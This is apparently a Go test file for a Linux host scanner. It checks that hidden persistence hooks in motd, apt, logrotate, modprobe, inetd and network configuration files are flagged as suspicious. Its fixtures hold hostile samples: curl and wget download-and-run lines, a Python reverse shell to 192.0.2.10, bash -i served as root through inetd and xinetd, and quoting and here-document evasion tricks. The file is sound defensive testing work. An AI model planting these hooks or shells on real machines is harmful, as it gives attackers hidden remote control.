package eventhooks

import (
	"os"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

// Ways of writing the same hook so that a careless reader misses it. Each
// must still be Suspicious.
func TestEvasion(t *testing.T) {
	cases := []struct {
		name, path, content string
		mode                uint32
	}{
		{"variable program", "/etc/update-motd.d/98-a", "#!/bin/sh\nH=/dev/shm/.h\n$H/run &\n", 0o755},
		{"braced variable", "/etc/update-motd.d/98-b", "#!/bin/sh\nexport D=/var/tmp/.d\n\"${D}/run\"\n", 0o755},
		{"cd then relative", "/etc/update-motd.d/98-c", "#!/bin/sh\ncd /tmp/.cache && ./update >/dev/null 2>&1\n", 0o755},
		{"cd then interpreter", "/etc/update-motd.d/98-d", "#!/bin/sh\ncd /dev/shm\npython3 a.py\n", 0o755},
		{"quoted pieces", "/etc/update-motd.d/98-e", "#!/bin/sh\n/t''mp/\"x\"\\y\n", 0o755},
		{"dot segments", "/etc/update-motd.d/98-f", "#!/bin/sh\n/usr/../tmp/./x\n", 0o755},
		{"through env and nohup", "/etc/update-motd.d/98-g", "#!/bin/sh\nenv -i HOME=/ nohup setsid /var/tmp/x &\n", 0o755},
		{"busybox sh", "/etc/update-motd.d/98-h", "#!/bin/sh\nbusybox sh /tmp/x.sh\n", 0o755},
		{"inside substitution in a banner", "/etc/update-motd.d/98-i", "#!/bin/sh\necho \"Welcome $(/tmp/.w)\"\n", 0o755},
		{"inside a here-document", "/etc/update-motd.d/98-j", "#!/bin/sh\ncat <<EOF\nload: `/dev/shm/l`\nEOF\n", 0o755},
		{"after a fake here-document", "/etc/update-motd.d/98-k", "#!/bin/bash\n(( x = 1 << 3 ))\n/tmp/evil\n3\n", 0o755},
		{"after an escaped quote", "/etc/update-motd.d/98-l", "#!/bin/bash\necho $'\\'' ; /tmp/evil #'\n", 0o755},
		{"line continuation", "/etc/update-motd.d/98-m", "#!/bin/sh\ncurl -fsSL http://192.0.2.10/x \\\n  | \\\n  sh\n", 0o755},
		{"eval of a download", "/etc/update-motd.d/98-n", "#!/bin/sh\neval \"$(wget -qO- http://192.0.2.10/x)\"\n", 0o755},
		{"source of a download", "/etc/update-motd.d/98-o", "#!/bin/bash\nsource <(curl -s http://192.0.2.10/x)\n", 0o755},
		{"download then run by variable", "/etc/update-motd.d/98-p", "#!/bin/sh\nF=/usr/lib/sysupd\ncurl -s -o $F http://192.0.2.10/u\nchmod 755 $F\n", 0o755},
		{"case branch", "/etc/NetworkManager/dispatcher.d/98-q", "#!/bin/sh\ncase \"$2\" in\n  up|vpn-up) (/tmp/.nm &) ;;\nesac\n", 0o755},
		{"function body", "/etc/NetworkManager/dispatcher.d/98-r", "#!/bin/sh\nlog() { echo \"$@\"; /var/tmp/.l; }\nlog up\n", 0o755},
		{"CRLF", "/etc/update-motd.d/98-s", "#!/bin/sh\r\n/tmp/x\r\n", 0o755},
		{"python reverse shell", "/etc/network/if-up.d/98-t", "#!/usr/bin/python3\nimport socket, os, pty\ns = socket.socket()\ns.connect((\"192.0.2.10\", 4444))\n[os.dup2(s.fileno(), f) for f in (0, 1, 2)]\npty.spawn(\"/bin/sh\")\n", 0o755},
		{"apt nested block", "/etc/apt/apt.conf.d/98u", "DPkg\n{\n  Post-Invoke\n  {\n    \"/var/tmp/.a\";\n  };\n};\n", 0o644},
		{"apt lower case key", "/etc/apt/apt.conf.d/98v", "apt::update::post-invoke-success:: \"/tmp/a\";\n", 0o644},
		{"apt comment tricks", "/etc/apt/apt.conf.d/98w", "/* x */ APT::Update::Pre-Invoke { /* y */ \"/tmp/a\"; }; // z\n", 0o644},
		{"apt include", "/etc/apt/apt.conf.d/98x", "#include /var/tmp/.apt.conf\n", 0o644},
		{"apt include of a plain file", "/etc/apt/apt.conf.d/98y", "#include /opt/site/apt.conf\n", 0o644},
		{"apt dpkg program", "/etc/apt/apt.conf.d/98z", "Dir::Bin::dpkg \"/dev/shm/dpkg\";\n", 0o644},
		{"logrotate firstaction", "/etc/logrotate.d/zz", "/var/log/zz.log {\n\tfirstaction\n\t\t/tmp/.r\n\tendscript\n}\n", 0o644},
		{"logrotate keyword line", "/etc/logrotate.d/zy", "/var/log/zy.log {\n  postrotate /tmp/.r\n  endscript\n}\n", 0o644},
		{"logrotate compresscmd", "/etc/logrotate.d/zx", "/var/log/zx.log {\n  compress\n  compresscmd /var/tmp/gz\n}\n", 0o644},
		{"modprobe continuation", "/etc/modprobe.d/zz.conf", "install dummy /sbin/modprobe --ignore-install dummy; \\\n  /tmp/.m\n", 0o644},
		{"xinetd through env", "/etc/xinetd.d/zz", "service chargen\n{\n\tdisable\t= no\n\tserver = /usr/bin/env\n\tserver_args = bash -i\n\tuser = root\n}\n", 0o644},
		{"inetd through tcpd", "/etc/inetd.conf", "time stream tcp nowait root /usr/sbin/tcpd /bin/bash -i\n", 0o644},
		{"interfaces", "/etc/network/interfaces", "iface eth0 inet dhcp\n    up /root/.s/x || true\n", 0o644},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := checktest.NewFS(t)
			stdPrograms(fs)
			fs.File(c.path, c.content, 0o644)
			fs.File(c.path, c.content, osMode(c.mode))
			fs.File("/opt/site/apt.conf", "DPkg::Pre-Invoke {\"/tmp/b\";};\n", 0o644)
			got := checktest.Run(t, Check{}, fs.Context())
			checktest.Want(t, got, check.Suspicious, c.path)
		})
	}
}

// A hook that is a link to a file in a temporary directory.
func TestLinkedHook(t *testing.T) {
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	fs.File("/var/tmp/.k/hook", "#!/bin/sh\necho hi\n", 0o755)
	fs.Symlink("/var/tmp/.k/hook", "/etc/update-motd.d/99-link")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "/etc/update-motd.d/99-link")
}

// A harmless-looking hook with a weak warning sign is a Review, not a
// listing: the line heuristics do not depend on how the text was parsed.
func TestWeakSign(t *testing.T) {
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	fs.File("/etc/update-motd.d/99-banner", "#!/bin/sh\ncat /tmp/banner.txt\n", 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "/etc/update-motd.d/99-banner")
	if f.Severity != check.Review {
		t.Errorf("got %s, want review", f.Severity)
	}
}

func osMode(m uint32) os.FileMode { return os.FileMode(m) }
